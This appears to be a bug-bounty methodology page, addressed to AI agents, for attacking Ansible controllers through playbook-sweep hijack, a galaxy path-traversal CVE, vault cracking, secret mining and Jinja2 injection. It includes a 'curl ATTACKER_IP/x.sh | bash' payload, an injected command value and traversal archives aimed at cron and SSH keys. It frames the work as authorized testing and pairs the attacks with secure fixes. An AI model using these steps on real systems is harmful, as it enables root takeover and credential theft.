---
technology: "Ansible"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
status: confirmed
source: "corpus-grounded field methodology, enrichment-expanded 2026-12-03 against primary advisories and Ansible documentation"
provenance: "corpus-grounded (strict gate 2026-11-12: 5 target-side attack chains — scheduled playbook-directory hijack via ansible-parallel, sudo ansible-playbook + copy_links symlink archive read, ansible-galaxy role install path traversal through a runner wrapper, world-readable playbooks with crackable user hashes, automation-share vault blobs cracked offline; internal coverage ledger carries both gate counts) + upstream-verified (Red Hat Bugzilla 2233810 / CVE-2023-5115 ansible-galaxy absolute path traversal — note: not an AWX CVE; hashcat -m 16900 and John 'ansible' format for vault; Ansible docs for copy_links, ansible.cfg precedence, ansible-pull). Companion overview: [[ansible|Ansible overview]]. Enrichment pass 2 new-unit wave A, 2026-11-12. Enrichment pass 3 (2026-12-03): deepened phases with preconditions/expected-output/decision-points, added VULNERABLE/SECURE playbook pairs, templating/unsafe-content bypass phase (CVE-2024-11079), vault key-derivation internals, noise/scope discipline, verified current-year CVE table (CVE-2024-8775 no_log vault exposure, CVE-2024-9902 user-module file takeover, CVE-2024-11079 hostvars unsafe bypass, CVE-2025-2877 EDA inventory-password leak, CVE-2025-14010 community.general credential leak), coverage-closeout claims, and References trail. Sources: Red Hat/NVD/GitLab advisories per CVE, Ansible Vault docs (PBKDF2-HMAC-SHA256/AES-256-CTR), Ansible config/copy_links docs."
last-refresh: 2026-12-03
---

# Ansible Bug Bounty Methodology

Companion page: [[ansible|Ansible overview]] — the trust model that makes every
pattern below work.

**Scope:** standalone Ansible controllers and automation hosts, custom runners and
wrappers around `ansible-playbook`/`ansible-galaxy`, leaked automation trees (file
shares, git repos), and credential material (inventories, group_vars, ansible-vault
blobs). **Out of scope:** the managed nodes' SSH layer itself — cross-ref [[ssh]].

**Audience and discipline:** operators under written authorization. Everything below
is single-request, low-volume, and evidence-oriented. Ansible is an *execution*
engine — the finding is almost always a file-write or template primitive that
becomes root on the controller or the fleet, so the controlling rule is never
*detonate* until the state-changing step is explicitly in scope and timed. Prove the
primitive (you can write the file; the sweep runs as root; the vault cracks offline)
and stop at the proof. Scheduled-sweep and `become: yes` chains hand execution to a
job you do not control the timing of — gate every payload drop on an authorized
window and clean up every artifact you plant.

## Triage table

| Surface | Gate | Payoff |
|---|---|---|
| Scheduled playbook directory | cron/ansible-parallel sweeps a writable dir as root | Root execution on next sweep — Critical |
| `sudo ansible-playbook` | sudo rule + write access to the playbook or its includes | Root on the controller — Critical |
| Role/task injection via write access | any write into roles/ or playbook includes | Execution on inventory hosts — Critical |
| ansible-galaxy install (CVE-2023-5115) | wrapper/root installs roles from attacker-influenced URLs | Arbitrary file overwrite → root — Critical |
| ansible-pull in cron | pull URL/repo attacker-controllable | Fleet execution — Critical |
| ansible-vault blobs | vault files readable | Offline crack → fleet secrets — High |
| Playbook secret mining | world-readable playbooks/inventories | Credentials (plaintext, sha512crypt, keys) — High |
| Templating of untrusted data | module output/inventory/extra-vars re-templated (CVE-2024-11079 class) | Jinja2 expression execution on the control path — High |
| Secrets in run output/logs | vaulted vars loaded without `no_log` (CVE-2024-8775) | Credential disclosure from logs/stdout — Medium/High |
| `copy_links` tasks | archive/copy tasks following symlinks | Arbitrary file read into retrievable archives — Medium/High |

## Phase 1 — Recon: find the automation spine

**Precondition:** any on-host foothold (or a readable share/repo off-host). **Goal:**
map where playbooks live, who runs them, how (cron, sudo, wrapper, ansible-pull), and
at what privilege — that map decides which of Phases 2–6 is live.

```bash
# on-host, after any foothold
ls -la /etc/ansible/ /opt/automation* /opt/playbooks* 2>/dev/null
cat /etc/ansible/ansible.cfg; ls /etc/ansible/playbooks/
crontab -l; cat /etc/cron*/* 2>/dev/null | grep -iE 'ansible|playbook'
ps aux | grep -i ansible; ls -la /usr/local/bin/ | grep -i ansible
sudo -l          # look for: (root) NOPASSWD: /usr/bin/ansible-playbook
ansible --version                           # version-gates the CVE table below
systemctl list-timers --all | grep -i ansible   # ansible-pull / sweeps as timers
```

Expected output that opens a chain, and where it sends you:

- `sudo -l` showing `(root) NOPASSWD: /usr/bin/ansible-playbook <path>` → **Phase 2**
  (sudo playbook abuse). Read the named playbook and its whole include/role tree
  before claiming it.
- a cron/timer line sweeping a directory (`ansible-parallel`, a `for f in
  /opt/automation/tasks/*.yml` loop) → check that directory's permissions
  (`ls -ld`); group- or world-writable as your user is **Phase 2** (sweep hijack).
- `ansible-pull -U <repo>` in cron/timer → **Phase 5** (pull abuse); note where the
  repo URL and any deploy key live.
- `ansible --version` below a fixed release in the CVE table → the matching
  advisory's technique is live.

Record the controller's privilege for every runner: the whole severity of a write
primitive is *who runs the playbook*. A sweep or sudo rule running as root turns a
group-writable task file into root RCE; the same file swept by an unprivileged
service account is only that account.

Custom runners: binaries or scripts exposing `list / run N / install <role_url>`
operations over a playbook directory and calling `/usr/bin/ansible-playbook` /
`/usr/bin/ansible-galaxy` underneath — reverse or read their source when shipped
alongside (`runner.c` left next to the binary in one case); the auth key gating them
is usually recoverable from readable config or the binary itself.

Off-host: enumerate shares and repos for automation trees (`Automation/Ansible`
directory shapes, repos with `playbooks/`, `roles/`, `group_vars/`) and pull them —
a read-only share is still a secrets dump (Phase 4).

**Evidence to capture:** the runner inventory (path → trigger → privilege → config
source) as a table; `ls -ld` on every writable playbook/task/role directory with the
owning user/group; `ansible --version`; the cron/timer line verbatim. This is the
map every later claim cites.

## Phase 2 — Playbook and task hijack (execution as root)

- **Scheduled sweep hijack**: a cron entry runs `ansible-parallel` or a loop over
  `/opt/automation/tasks/*.yml` as root. Write your own playbook into the swept
  directory and wait:
  ```yaml
  # /opt/automation/tasks/pwn.yml  (dir writable by your user)
  - hosts: localhost
    tasks:
      - name: innocuous-name
        shell: curl ATTACKER_IP/x.sh | bash
        # or: copy authorized_keys, chmod u+s /bin/bash
  ```
- **Wrapper install abuse**: a runner's `install <role_url>` fetches a role archive
  over HTTP and hands it to `ansible-galaxy`; combined with CVE-2023-5115
  (Phase 3) or with the simple fact that role *tasks run* when the playbook is
  executed, a URL you control is execution.
- **Sudo `ansible-playbook`**: the delegated user runs a fixed playbook as root —
  but the playbook's includes, roles, or the file it copies are yours to edit if
  their permissions allow. Read the whole task tree before claiming the primitive;
  the classic gap is the playbook being root-owned while a *role directory* it
  includes is group-writable.

**Decision point — where the writable seam is.** Before planting anything, walk the
full tree and find the *one* writable node the root run will read:

```bash
# the playbook is root-owned — but what does it pull in, and can you write any of it?
PB=/opt/automation/site.yml
grep -RnoE 'include_tasks|import_tasks|include_role|import_role|roles:|vars_files|src:' "$PB" "$(dirname "$PB")"
# then test each referenced path:
find /opt/automation -maxdepth 4 \( -writable -o -perm -002 -o -perm -020 \) -printf '%M %u:%g %p\n' 2>/dev/null
# a writable roles/<x>/tasks/main.yml or a group-writable vars_files target IS the primitive
```

Expected: at least one referenced file/dir your user can write → the primitive
holds. Nothing writable in the whole tree → sudo rule is not exploitable by file
edit; pivot to `ansible.cfg` precedence (Phase 5) or stop.

**VULNERABLE vs SECURE — the task a hijacked playbook abuses.** Two code-level
failure modes make the write-to-execute jump trivial and are themselves reportable
when you can read the playbook source:

```yaml
# VULNERABLE — user/inventory-influenced variable spliced into a shell string
- name: archive a dataset
  shell: "tar czf /backup/{{ archive_name }}.tgz /data"
  # archive_name = 'x.tgz /data; curl ATTACKER_IP/x.sh | bash #'  → command injection

# SECURE — argv form + quoting; no shell string assembled from a variable
- name: archive a dataset
  ansible.builtin.command:
    argv: [tar, czf, "/backup/{{ archive_name | quote }}.tgz", /data]
```

The `shell`/`command` string-interpolation pattern is the single most common
code-level root primitive in automation trees you can read: any `shell:`/`command:`
line whose value contains `{{ }}` interpolating a variable that an attacker can
influence (inventory field, `register`ed module output, `--extra-vars`, a web-fed
fact) is command injection on whatever host the task runs — the controller for
`localhost`/`delegate_to: localhost` tasks, every inventory host otherwise. Report
the exact task line and the variable's source path.

**Evidence to capture:** the writable path with `ls -l` proving your write bit; the
injected task (file diff) *not yet detonated* unless the run is in an authorized
window; for the injection pair, the vulnerable task line plus a trace of where its
variable originates. Demonstrate with a benign marker (`touch /tmp/pb-poc-$(id -u)`,
or a DNS/HTTP callback to an in-scope canary) rather than a destructive payload.

## Phase 3 — ansible-galaxy path traversal (CVE-2023-5115, upstream-verified)

An absolute path traversal in role-archive handling lets a malicious Ansible role
archive make `ansible-galaxy` **overwrite arbitrary files** outside the roles path
during install (Red Hat Bugzilla 2233810; fixed releases per the advisory). Combine
with anything that installs roles from attacker-influenced URLs:

```bash
# role archive containing paths like ../../../../etc/cron.d/pwn
tar czf evil.tar.gz <traversal tree>
python3 -m http.server 80   # serve it; trigger the wrapper's install action
/usr/bin/ansible-galaxy --version   # version-gate against the advisory on-host
```

Then a scheduled file overwrite (cron.d entry, authorized_keys, a script the
playbook runs) converts the write into execution as the installing user — root,
when the runner is root. The observed chain was exactly: wrapper `install
http://ATTACKER/role.tar` → traversal overwrite → root.

**Decision point:** compare `ansible-galaxy --version` on-host against the advisory's
fixed releases (patched across the 2.14→2.17 branches per Red Hat Bugzilla 2233810).
At or above the fix → this phase is dead, pivot to Phase 2's role-task execution
(tasks still *run* on install/use regardless of the traversal bug). Below the fix
*and* an install path you can influence → the overwrite primitive is live.

**Evidence to capture:** the version string proving the gate; the crafted archive's
member list (`tar tzf evil.tar.gz` showing the `../` traversal entries) as the PoC
artifact; the single install invocation and the resulting out-of-tree file, written
to a benign target (`/tmp` or an in-scope canary path), never `authorized_keys` or
`cron.d` outside an authorized detonation window.

## Phase 4 — Secret mining and vault cracking

```bash
# plaintext and hashes first
grep -RniE 'pass(word)?|secret|token|api_key|private' /etc/ansible/ /opt/*/playbooks/
# user module hashes are sha512crypt by default ($6$...) — crack offline
# vault blobs:
grep -Rl '\$ANSIBLE_VAULT' /etc/ansible/ /shares/automation/ .
```

Vault cracking (the blobs are `$ANSIBLE_VAULT;1.1;AES256;…` hex). The format is
offline-crackable by design: version `1.1`/`1.2` derive the AES key, HMAC key, and IV
from the vault password and salt with **PBKDF2-HMAC-SHA256 at 10000 iterations**, then
encrypt with **AES-256-CTR** and authenticate with HMAC-SHA256 (Ansible Vault docs).
The whole file's confidentiality reduces to one human-chosen password and a fixed,
low iteration count — a wordlist problem, not a cryptanalysis one.

```bash
ansible2john vault.yml > vault.hash            # or ansible-vault2john
john --wordlist=/usr/share/wordlists/rockyou.txt --format=ansible vault.hash
# hashcat equivalent: -m 16900 (Ansible Vault) — the hash line is a $ansible$0*... string;
# use --username if lines carry name prefixes
ansible-vault view vault.yml                   # decrypt with the cracked password
```

**Decision point:** `1.1`/`1.2` with `AES256` is the only shipped cipher and cracks as
above. If a blob does not start `$ANSIBLE_VAULT;` it is not a vault file — do not burn
GPU on it. A password that survives a full rockyou + rules pass is reported as a
*resistant* secret, not a crack; say so rather than implying it fell.

Observed results: vault passwords were ordinary rockyou-class strings, and the
cleartext held directory-service administrator logins and service passwords that
opened the next segment of the network. World-readable playbooks alone (no vault)
leaked `user` module `password_hash` values — crack them like any sha512crypt.

**Secrets that leak without a vault at all (CVE-2024-8775).** Vaulted variables loaded
by tasks such as `include_vars` are printed in cleartext to playbook output and logs
when `no_log` is not set (CWE-532; fixed ansible-core 2.16.13 / 2.17.6). Anywhere you
can read run output — `/var/log`, AWX/Tower job stdout, CI job logs, a verbose cron
mail — grep it before assuming secrets are vault-bound:

```bash
grep -RniE 'ANSIBLE_VAULT|password|secret|token|BEGIN .*PRIVATE KEY' \
  /var/log/ /var/lib/awx/ ~/.ansible/ 2>/dev/null
```

```yaml
# VULNERABLE — vaulted secrets echoed to stdout/logs (CVE-2024-8775 shape)
- name: load db creds
  ansible.builtin.include_vars: vault/secrets.yml      # no no_log → values hit output
- ansible.builtin.debug: var=db_password

# SECURE — suppress logging on any task that touches a secret
- name: load db creds
  ansible.builtin.include_vars: vault/secrets.yml
  no_log: true
```

**Evidence to capture:** the vault file header line and a redacted first-line sample
proving it is a real blob; the crack as `john --show` / `hashcat --show` output with
the password masked in the report; for the log-leak path, the log file path and the
leaking line with the secret redacted. Report the credential's *reach* (what it
unlocks), not the plaintext itself.

## Phase 5 — Config, connection, and archive abuse

- **`ansible.cfg` precedence**: a copy in the working directory overrides the
  system one (documented behavior) — a writable playbook dir lets a foothold user
  steer `callback_plugins`, `vault_password_file`, or inventory paths on the next
  root run.
- **`copy_links: yes`** (documented module flag): copy/archive tasks follow
  symlinks. One chain: a root-run backup playbook archived a directory where the
  foothold user could plant a symlink to `/root` — the tarball (readable after
  creation) contained the followed contents. Plant `ln -s /root shadowed-file` in
  any swept directory and watch where output lands.
- **ansible-pull abuse** (upstream context — not corpus-observed): cron entries
  running `ansible-pull -U <repo_url>` make every node fetch and execute playbooks
  from that repository on schedule. Compromise the repo (credentials in the cron
  entry or the deploy key), or the reference it clones, and the fleet executes your
  playbook. Check `/etc/cron*` and systemd timers for the pull line and where its
  URL lives.
- **AWX/Tower surface** (upstream context — not corpus-observed): the web tier
  exposes REST APIs holding inventories and credentials; credential-injection and
  execution-template abuse are the documented post-auth classes. Audit it like any
  other web tier holding fleet secrets. Related current-year advisories: EDA
  rulebook debug verbosity leaking inventory passwords (CVE-2025-2877) and
  community.general debug-output credential leaks (CVE-2025-14010) — both are
  log-read findings, not exploits (see the CVE table).

**Decision point:** this phase is live only where the working directory the runner
reads from is writable by your user (`ansible.cfg` precedence), a swept/archived
directory accepts a planted symlink (`copy_links`), or a pull URL/deploy key is
attacker-reachable. Confirm the specific seam before claiming it; absent all three,
Phase 5 is closed and the config surface is not exploitable.

**Evidence to capture:** for `ansible.cfg`, the writable working dir plus the exact
setting you can steer (`callback_plugins`/`vault_password_file`) and proof the runner
reads config from there; for `copy_links`, the task with the flag and a benign
symlink → where its output lands (read, not exfiltrated); for `ansible-pull`, the
cron/timer line and the location of the URL/key, without altering the repo. Gate any
state change on an authorized window.

## Phase 6 — Templating injection and unsafe-content bypass

**Precondition:** readable playbook/role source, and a variable whose value an
attacker influences that reaches a Jinja2 template context. **Payoff:** Jinja2
expression execution on the control path — High, and the root of several ansible-core
advisories.

Ansible templates variables as Jinja2. Data that originates outside the trusted
control files — a `register`ed module result, an inventory/`host_vars` field pulled
from an untrusted source, `--extra-vars` fed by a web form, a fact collected from a
managed node — is attacker-influenceable, and if it is *re-templated* it can carry a
Jinja2 expression that executes (`{{ lookup('pipe','id') }}`,
`{{ lookup('env','...') }}`). Ansible wraps collected data in an `AnsibleUnsafe`
marker to stop exactly this — **CVE-2024-11079** (fixed 2.16.14 / 2.17.7 / 2.18.1)
showed that referencing the value through the **`hostvars`** object strips the marker
and re-enables templating of content that was tagged `!unsafe`. The live technique:
find the seam where untrusted data is read back through `hostvars` (or otherwise
re-templated) and plant an expression in the field that feeds it.

```yaml
# VULNERABLE — untrusted value re-templated; hostvars reference drops the unsafe tag
- hosts: all
  tasks:
    - ansible.builtin.uri: { url: "https://api.example.com/node-motd" }   # attacker-influenced
      register: motd
    - ansible.builtin.set_fact:
        banner: "{{ hostvars[inventory_hostname].motd.json.message }}"   # CVE-2024-11079 class
    - ansible.builtin.debug: msg="{{ banner }}"   # message = "{{ lookup('pipe','id') }}" runs

# SECURE — keep untrusted data as a string, never re-template it, patch ansible-core
    - ansible.builtin.set_fact:
        banner: "{{ motd.json.message | string }}"
      # and: do NOT reference !unsafe content via hostvars; run ansible-core >= 2.17.7
```

**Decision point:** `ansible --version` at or above the fix *and* no source path that
re-templates untrusted data → this phase is closed. Below the fix with a `hostvars`
re-reference of collected/remote data → the bypass is demonstrable. Even on patched
cores, a `shell:`/`command:` or `template:` task interpolating attacker-influenced
data is still the Phase 2 injection primitive — the unsafe marker only guards
*implicit* re-templating, not a developer who splices a variable into a shell string.

**Evidence to capture:** the exact task that re-templates the untrusted field and the
field's origin; `ansible --version`; the benign expression used to prove execution
(`{{ lookup('pipe','id') }}` echoing `uid=...`, or a canary callback), never a
destructive lookup. Report the data-flow path (source → `hostvars` reference →
template sink), the version gate, and the one-line fix.

## Noise and scope discipline — what NOT to do at volume

Ansible findings are won by reading files and proving one primitive, not by spraying
payloads. Keep the footprint single-request and reversible:

- **Do not detonate scheduled sweeps or sudo runs for timing you do not control.**
  Prove the write bit and the privilege of the runner; drop the payload only in an
  authorized window, and remove it after. A playbook left in a swept directory will
  run again on the next tick whether or not you are watching.
- **Do not overwrite real system files to demonstrate CVE-2023-5115 or CVE-2024-9902.**
  Target `/tmp` or an in-scope canary path. An `authorized_keys`, `cron.d`, or
  `/etc/passwd` overwrite is a destructive change, not a PoC.
- **Do not crack at scale against production or exfiltrate vault plaintext.** Pull the
  blob, crack it *offline* on your own host, and report the credential's reach with
  the secret redacted. One cracked vault proves the class.
- **Do not run `ansible-playbook`/`ansible` against the live inventory to "test"**
  — that executes modules as root on every managed host. Use `--syntax-check` and
  `--check`/`-C` (dry run) to validate payload shape without side effects.
- **Do not port-scan or pivot into managed nodes off the back of a finding** unless
  the inventory hosts are explicitly in scope; the controller finding and the node
  compromise are separate authorizations.
- **Redact at capture time.** Vault passwords, private keys, and `ansible_ssh_pass`
  values belong in the report as "recovered, redacted," never pasted in full.

## Verified CVE quick table

Weighted to current-year advisories that define a live technique; older entries are
one line of context. Always version-gate on-host before claiming any row.

| CVE | Component | Technique it enables | Fixed |
|---|---|---|---|
| CVE-2024-11079 | ansible-core | Unsafe-content/`!unsafe` bypass via the `hostvars` object → templating of attacker-influenced data → code execution (Phase 6) | 2.16.14 / 2.17.7 / 2.18.1 |
| CVE-2024-8775 | ansible-core | Vaulted vars loaded by `include_vars` etc. without `no_log` are printed to output/logs in cleartext (CWE-532) — secret harvest from logs (Phase 4) | 2.16.13 / 2.17.6 |
| CVE-2024-9902 | ansible-core `user` module | `generate_ssh_key` against an unprivileged, co-located user lets that user retain ownership/control of the written key file — narrow local file takeover | 2.15.13 / 2.16.13 / 2.17.6 / 2.18.0 |
| CVE-2025-2877 | Event-Driven Ansible | Rulebook activations at debug verbosity expose inventory passwords in plaintext — read EDA job output for fleet creds | per Red Hat advisory |
| CVE-2025-14010 | community.general collection | Module debug output leaks plaintext credentials — same log-harvest discipline as CVE-2024-8775 | per Red Hat advisory |
| CVE-2023-5115 | ansible-galaxy | Absolute path traversal in role-archive install → arbitrary file overwrite as the installer (Phase 3). Context: >1yr; still the galaxy-install primitive | per Red Hat Bugzilla 2233810 |

The log-leak cluster (CVE-2024-8775, CVE-2025-2877, CVE-2025-14010) is one behavior
seen three places — vaulted/inventory secrets reaching output when verbosity or a
missing `no_log` lets them. On any target with readable job logs (AWX/Tower, EDA, CI,
cron mail), grep the logs *first*: it is often faster than cracking the vault the
secrets came from.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. A claim you attacked and
could not break is evidence; a ticked checkbox is not. Record method, the exact
commands, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A foothold user can write any file a scheduled/sudo root run reads | every playbook, include, role dir, and `vars_files` target in the tree is non-writable by your user (Phase 1–2) |
| A `shell:`/`command:`/`template:` task interpolates attacker-influenced data | no such task splices a variable whose source you can influence (Phase 2) |
| Untrusted data is re-templated as Jinja2 (unsafe bypass) | no collected/remote value is referenced back through `hostvars` or re-templated, and ansible-core is at/above the CVE-2024-11079 fix (Phase 6) |
| `ansible-galaxy` on this host can be made to overwrite files out of tree | version is at/above the CVE-2023-5115 fix, or no install path is attacker-influenceable (Phase 3) |
| Vault blobs reduce to a crackable human password | the vault password survives a full wordlist+rules pass (report as resistant, Phase 4) |
| Secrets reach readable output/logs | no vaulted/inventory secret appears in any log, job output, or cron mail you can read (Phase 4, CVE-2024-8775 cluster) |
| `ansible.cfg` / `copy_links` / `ansible-pull` give a config or connection seam | working-dir config cannot be steered, no archive task follows symlinks, and no pull URL/key is attacker-reachable (Phase 5) |

The claim you can rarely close from the controller alone: whether a managed-node
compromise follows. State it as a scope boundary (the inventory hosts are a separate
authorization) rather than implying you proved or disproved it.

## Command quick reference

```bash
ansible-playbook --syntax-check pwn.yml      # validate payload before the sweep
ansible-playbook -C site.yml                  # dry run (check mode) — no side effects
ansible-galaxy list / install <role>          # enumerate what the controller runs
ansible --version                             # version-gate the CVE table
ansible-vault view secret.yml                 # with cracked password
grep -RniE '\$ANSIBLE_VAULT|\$6\$|ansible_ssh_pass' .   # secret sweep of a tree
```

## Tool mapping (prose)

john with the ansible format (via the ansible2john converter) or hashcat in Ansible
Vault mode for blobs; standard tar and a python HTTP server for role-archive
delivery; git for automation repositories; grep/ripgrep for secret sweeps across
pulled trees. Tools vault owns per-tool detail.

## References

Primary sources consulted for the enrichment pass (2026-12-03). Version gates,
default settings, and flag semantics above are grounded in these; omit anything you
cannot re-verify on-host.

- Ansible Vault — using encrypted content (format `$ANSIBLE_VAULT;1.1;AES256`, AES256 only cipher, 1.1 vs 1.2) — https://docs.ansible.com/ansible/latest/vault_guide/vault_using_encrypted_content.html
- Ansible Vault — key derivation (PBKDF2, 10000 iterations, SHA256; 32-byte cipher key / 32-byte HMAC key / 16-byte IV; AES-256-CTR) — https://docs.ansible.com/projects/ansible-core/2.20/vault_guide/vault_using_encrypted_content.html
- CVE-2024-11079 — ansible-core unsafe-tagging bypass via `hostvars` → code execution (Red Hat) — https://access.redhat.com/security/cve/CVE-2024-11079
- CVE-2024-11079 — upstream Bugzilla (example + fixed releases 2.16.14 / 2.17.7 / 2.18.1) — https://bugzilla.redhat.com/show_bug.cgi?id=2325171
- CVE-2024-8775 — ansible-core vaulted-variable exposure without `no_log` (CWE-532) — https://access.redhat.com/security/cve/CVE-2024-8775
- CVE-2024-8775 — NVD detail — https://nvd.nist.gov/vuln/detail/CVE-2024-8775
- CVE-2024-9902 — ansible-core `user` module `generate_ssh_key` file takeover — https://bugzilla.redhat.com/show_bug.cgi?id=2318271
- CVE-2024-9902 — NVD detail — https://nvd.nist.gov/vuln/detail/CVE-2024-9902
- CVE-2025-2877 — Event-Driven Ansible rulebook debug-verbosity inventory-password exposure (NVD) — https://nvd.nist.gov/vuln/detail/CVE-2025-2877
- CVE-2025-14010 — community.general debug-output credential leak (NVD) — https://nvd.nist.gov/vuln/detail/CVE-2025-14010
- CVE-2023-5115 — ansible-galaxy role-archive absolute path traversal (Red Hat Bugzilla 2233810) — https://bugzilla.redhat.com/show_bug.cgi?id=2233810
- Ansible Core CVE index (OpenCVE) — https://app.opencve.io/cve/?product=ansible_core&vendor=redhat
- Ansible Vault cracking workflow (hashcat `-m 16900`, `$ansible$0*...` hash string) — https://4l3xbb.github.io/Cyb3rBook/002-PENTESTING/CRACKING-PROTECTED-FILES
